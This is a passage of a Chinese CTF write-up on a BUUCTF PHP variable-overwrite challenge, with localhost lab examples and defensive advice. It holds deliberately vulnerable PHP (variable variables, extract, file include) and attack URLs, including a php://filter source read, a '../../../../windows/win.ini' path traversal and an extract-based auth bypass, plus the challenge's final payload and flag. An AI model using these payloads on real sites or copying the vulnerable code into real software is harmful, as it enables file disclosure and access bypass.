条件满足，执行 `exit($handsome)`。

### 5.5 完整执行流程

```
URL: ?handsome=flag&flag=handsome

步骤1：变量覆盖（第二轮 foreach）
├── 参数1: handsome=flag  → 执行 $handsome = $flag
└── 参数2: flag=handsome  → 执行 $flag = $handsome

步骤2：条件判断（第三轮 foreach）
├── 遍历到参数 flag: $_GET['flag'] = "handsome"，$x = "flag"
│   └── "handsome" === "flag"? ❌ 不满足
├── 遍历到参数 handsome: $_GET['flag'] = "handsome"，$x = "handsome"
│   └── "handsome" === "handsome"? ✅
│   └── "handsome" !== "flag"? ✅
│   └── 执行 exit($handsome)

步骤3：输出
└── $handsome 已被覆盖为 $flag 的值
└── 输出 flag
```

### 5.6 问题&分析：为什么两个参数的顺序那么重要？

PHP 遍历 GET 参数的顺序与参数在 URL 中出现的顺序一致。

#### 顺序1：`?handsome=flag&flag=handsome` ✅ 成功

```
遍历顺序：
1. handsome=flag → $handsome = $flag  (此时 $flag 还是真正的 flag)
2. flag=handsome → $flag = $handsome  (此时 $handsome 已经是 flag)

然后条件判断：
$_GET['flag'] = 'handsome'，遍历到 handsome 参数时触发 exit($handsome)
$handsome 的值 = 真正的 flag → 输出 flag
```

#### 顺序2：`?flag=handsome&handsome=flag` ❌ 输出 "yds"

```
遍历顺序：
1. flag=handsome → $flag = $handsome  (此时 $handsome = "yds")
   → 执行后 $flag 变成了 "yds"（真正的 flag 被覆盖了丢失了！）
2. handsome=flag → $handsome = $flag  (此时 $flag 已经被覆盖，已经是 "yds")
   → 执行后 $handsome 变成了 "yds"

条件判断：
$_GET['flag'] = 'handsome'，遍历到 handsome 参数时触发 exit($handsome)
$handsome 的值 = "yds" → 输出 "yds"
```

#### 核心区别

|             顺序              | 第一步操作          | $flag 值变化   | 最终 $handsome | 输出    |
| :---------------------------: | ------------------- | -------------- | -------------- | ------- |
| `handsome=flag&flag=handsome` | `$handsome = $flag` | 保持不变       | 真正的 flag    | ✅ flag  |
| `flag=handsome&handsome=flag` | `$flag = $handsome` | 被覆盖成 "yds" | "yds"          | ❌ "yds" |

#### 关键点

**真正的 flag 只在 `$flag` 变量中**。一旦 `$flag` 被覆盖，就永远丢失了！

所以正确的顺序必须是：

1. **先让 `$handsome` 获取真正的 flag**
2. **再覆盖 `$flag` 就没关系了**（因为我们已经把 flag 保存在 `$handsome` 里了）

错误顺序中，第一步就把唯一的 `$flag` 覆盖成了 "yds"，导致真正的 flag 丢失，后面再怎么操作也拿不回来了。

#### 结论

```php
// ✅ 正确顺序：先保存 flag 到 handsome
?handsome=flag&flag=handsome

// ❌ 错误顺序：先覆盖了 flag 变量
?flag=handsome&handsome=flag
```



---

## 六、更多变量覆盖例子

### 6.1 例1：简单的变量覆盖

```php
<?php
/**
 * 简单变量覆盖示例
 * 类型：直接赋值 $$k = $v
 * 测试：?secret=123
 */

$secret = "hidden";
foreach($_GET as $k => $v) {
    $$k = $v;
}
echo $secret;
?>
```

**正常访问**：

```
http://localhost:8000/simple.php
```

**输出：**

```
hidden
```

 **攻击**：

```http
http://localhost:8000/simple.php?secret=123
```

**页面显示：**

```
123
```



### 6.2 例2：间接变量覆盖（本题类型）

```php
<?php
/**
 * 间接变量覆盖示例（修复版）
 * 类型：$$k = $$v
 * 测试：?output=flag&show=output
 */

$flag = "flag{secret_flag_here}";
$output = "nothing";

echo "=== 初始值 ===\n";
echo "\$flag = \"$flag\"\n";
echo "\$output = \"$output\"\n\n";

echo "GET 参数: " . json_encode($_GET) . "\n\n";

echo "=== 执行变量覆盖 ===\n";
foreach($_GET as $k => $v) {
    echo "执行: \${$k} = \${$v}\n";
    $$k = $$v;
}

echo "\n=== 变量覆盖后 ===\n";
echo "\$flag = \"$flag\"\n";
echo "\$output = \"$output\"\n\n";

echo "=== 条件判断 ===\n";
// 修复：使用 $_GET['show'] 的值来匹配参数名
$show_value = isset($_GET['show']) ? $_GET['show'] : null;

foreach($_GET as $param_name => $param_value) {
    echo "检查参数: {$param_name} = {$param_value}\n";
    if($show_value === $param_name && $param_name !== 'show') {
        echo "条件满足！输出: \$output = \"$output\"\n";
        exit($output);
    }
}

echo "条件不满足，程序继续...\n";
echo "最终输出: " . $output . "\n";
?>
```

**正常访问：**

```http
http://localhost:8000/example02.php
```

**页面显示：**

```
=== 初始值 === $flag = "flag{secret_flag_here}" $output = "nothing" GET 参数: [] === 执行变量覆盖 === === 变量覆盖后 === $flag = "flag{secret_flag_here}" $output = "nothing" === 条件判断 === 条件不满足，程序继续... 最终输出: nothing 
```

**攻击**：

```http
http://localhost:8000/example02.php?output=flag&show=output
```

**页面显示：**

```
=== 初始值 === $flag = "flag{secret_flag_here}" $output = "nothing" GET 参数: {"output":"flag","show":"output"} === 执行变量覆盖 === 执行: $output = $flag 执行: $show = $output === 变量覆盖后 === $flag = "flag{secret_flag_here}" $output = "flag{secret_flag_here}" === 条件判断 === 检查参数: output = flag 条件满足！输出: $output = "flag{secret_flag_here}" flag{secret_flag_here}
```



### 6.3 例3：extract 函数导致的变量覆盖

```php
<?php
$auth = false;
extract($_GET);
if ($auth) {
    echo "Admin access!";
}
?>
```

**正常访问：**

```http
http://localhost:8000/example03.php
```

**页面显示：**

```
（无输出）
```

**攻击1：**

```http
http://localhost:8000/example03.php?auth=1
```

**页面显示：**

```
Admin access!
```

**攻击2：**

```http
http://localhost:8000/example03.php?auth=true
```

**页面显示：**

```
Admin access!
```



### 6.4 例4：parse_str 导致的变量覆盖

```php
<?php
$var = "original";
if (isset($_SERVER['QUERY_STRING'])) {
    parse_str($_SERVER['QUERY_STRING']);
}
echo $var;
?>
```

**正常访问：**

```http
http://localhost:8000/example04.php
```

**页面显示：**

```
original
```

**攻击：**

```http
http://localhost:8000/example04.php?var=malicious
```

**页面显示：**

```
malicious
```



### 6.5 例5：变量覆盖 + 文件包含

**前提：**

在项目的根目录下，创建文件：

1、home.php，文件内容是：

```
<?php
echo "This is home.php";
?>
```

2、example05.php，文件内容是：

```php
<?php

// example05.php

$page = "home.php";

foreach($_GET as $k => $v) {
    $$k = $v;
}

include $page;

?>
```

3、test.txt，文件内容是：

```
Hello World!
```

4、config.txt，文件内容是：

```
database_password=secret123
```



**正常访问：**

```http
http://localhost:8000/example05.php
```

**页面显示：**

```
This is home.php
```



**攻击1：**读取文本文件

```http
http://localhost:8000/example05.php?page=test.txt
```

✅ 输出：

```
Hello World!
```



**攻击2：**读取其他文本文件

```http
http://localhost:8000/example05.php?page=config.txt
```

✅ 输出：

```
database_password=secret123
```



**攻击3：**读取自身文件

```http
http://localhost:8000/example05.php?page=example05.php
```

输出：

```
Fatal error: Maximum execution time of 30 seconds exceeded in example05.php on line 5
```

**问题原因：**

😅 **无限循环了！** 这是一个经典的**文件包含递归**问题。

```php
<?php
$page = "home.php";
foreach($_GET as $k => $v) {
    $$k = $v;
}
include $page;  // 包含 example05.php 自身
?>
```

**执行流程：**

```
1. 访问 ?page=example05.php
2. 变量覆盖: $page = "example05.php"
3. include "example05.php"
4. 再次执行 example05.php
5. 再次 include "example05.php"
6. 无限循环...
7. 30 秒后超时
```

**为什么会无限循环？**

| 步骤 | 操作                           | 说明         |
| :--: | ------------------------------ | ------------ |
|  1   | 访问 `?page=example05.php`     | 第一次请求   |
|  2   | `include "example05.php"`      | 包含自身     |
|  3   | 再次执行整个脚本               | 第二次执行   |
|  4   | 再次 `include "example05.php"` | 再次包含自身 |
|  5   | ...                            | 无限递归     |

**验证无限循环**

访问URL时观察：

- CPU 占用升高
- 30 秒后显示 `Maximum execution time exceeded`

**解决办法：**

使用 PHP 伪协议读取源码（推荐）

```http
http://localhost:8000/example05.php?page=php://filter/convert.base64-encode/resource=example05.php
```

这会返回 Base64 编码的源码，不会执行：

```
PD9waHANCg0KLy8gZXhhbXBsZTA1LnBocA0KDQokcGFnZSA9ICJob21lLnBocCI7DQoNCmZvcmVhY2goJF9HRVQgYXMgJGsgPT4gJHYpIHsNCiAgICAkJGsgPSAkdjsNCn0NCg0KaW5jbHVkZSAkcGFnZTsNCg0KPz4=
```

验证一下，解码，得到：

```php
<?php

// example05.php

$page = "home.php";

foreach($_GET as $k => $v) {
    $$k = $v;
}

include $page;

?>
```

**为什么会超时？**

```
┌─────────────────────────────────────────────────────────┐
│  第一次请求 example05.php                                 │
│  └── include "example05.php"                            │
│       └── 第二次请求 example05.php                        │
│            └── include "example05.php"                  │
│                 └── 第三次请求 example05.php              │
│                      └── ... (无限循环)                   │
└─────────────────────────────────────────────────────────┘
```

**攻击4：**

我使用的攻击机的环境是 Windows 10，所以，读取的文件以 windows/win.ini 为例子：

```http
http://localhost:8000/example05.php?page=../../../../windows/win.ini
```

输出：

```
; for 16-bit app support [fonts] [extensions] [mci extensions] [files] [Mail] MAPI=1 
```



**安全包含示例**

```php
<?php
/**
 * 安全的文件包含示例（PHP 5.6 兼容）
 */

// 白名单
$allowed = [
    'home.php',
    'about.php',
    'contact.php'
];

// PHP 5.6 兼容写法
if (isset($_GET['page'])) {
    $page = $_GET['page'];
} else {
    $page = 'home.php';
}

// 安全检查
if (in_array($page, $allowed)) {
    include $page;
} else {
    include 'home.php';
}
?>
```



**文件包含测试结果总结**

| URL                                                          | 结果              | 说明                                |
| ------------------------------------------------------------ | ----------------- | ----------------------------------- |
| `?page=test.txt`                                             | ✅ 显示内容        | 普通文件包含成功                    |
| `?page=example05.php`                                        | ❌ 超时            | 自身包含导致无限递归                |
| `?page=php://filter/convert.base64-encode/resource=example05` | ✅ 返回 Base64编码 | 读取源码（安全，无递归）            |
| `?page=../../../../windows/win.ini`                          | ✅ 显示内容        | 路径穿越成功，读取 Windows 系统文件 |

------



**重要教训**

**永远不要直接包含用户输入的文件路径！** 否则攻击者可以：

- 包含自身导致 DoS（无限递归）
- 包含敏感文件
- 包含远程恶意代码

现在体验到文件包含漏洞的威力了！🎯



---

## 七、变量覆盖的防御

### 7.1 避免使用可变变量

```php
// 危险
foreach($_GET as $k => $v) {
$$k = $v;
}

// 安全：不使用 $$
foreach($_GET as $k => $v) {
$allowed[$k] = $v;  // 存入数组
}
```

### 7.2 初始化变量

```php
// 危险
if ($admin) { ... }

// 安全：先初始化
$admin = false;
if ($_SESSION['role'] === 'admin') {
    $admin = true;
}
```

### 7.3 使用 extract 时指定标志

```php
// 危险
extract($_GET);

// 安全：不覆盖已有变量
extract($_GET, EXTR_SKIP);

// 或只允许特定前缀
extract($_GET, EXTR_PREFIX_ALL, 'user_');
```

### 7.4 禁用 register_globals（PHP 5.4+ 已移除）

PHP 5.4 之前，`register_globals=On` 会自动将 GET/POST 参数注册为变量，极其危险。现代 PHP 已默认禁用。

---

## 八、最终 Payload

```http
http://286e6dd7-fe9f-4bb4-95f1-c5afc35601a1.node5.buuoj.cn:81?handsome=flag&flag=handsome
```

---

## 九、Flag

```
flag{653615ec-0b59-4886-8473-0590c5b00e12}
```

---

## 十、总结

|    知识点    | 说明                                                         |
| :----------: | ------------------------------------------------------------ |
| **Git 泄露** | `.git/` 目录暴露，使用 GitHacker 下载源码                    |
| **变量覆盖** | `$$x = $$y` 允许攻击者动态修改变量值                         |
| **可变变量** | `$$var` 语法，变量名由另一个变量的值决定                     |
| **攻击技巧** | 先找出被覆盖的目标变量，保存它，再找出触发输出的条件，最后构造Payload |
| **防御方法** | 避免使用可变变量，初始化所有变量                             |

---

## 十一、参考资料

1. [PHP 可变变量手册](https://www.php.net/manual/zh/language.variables.variable.php)
2. [OWASP 变量覆盖漏洞](https://owasp.org/www-community/vulnerabilities/PHP_Configuration_Register_Globals)
3. [CTF Wiki - 变量覆盖](https://ctf-wiki.org/web/php/weaktype/#变量覆盖)

---

**Writeup 完成日期**：2026年4月21日
**靶机平台**：BUUCTF
**漏洞类型**：Git 泄露 + PHP 变量覆盖

✌✌✌

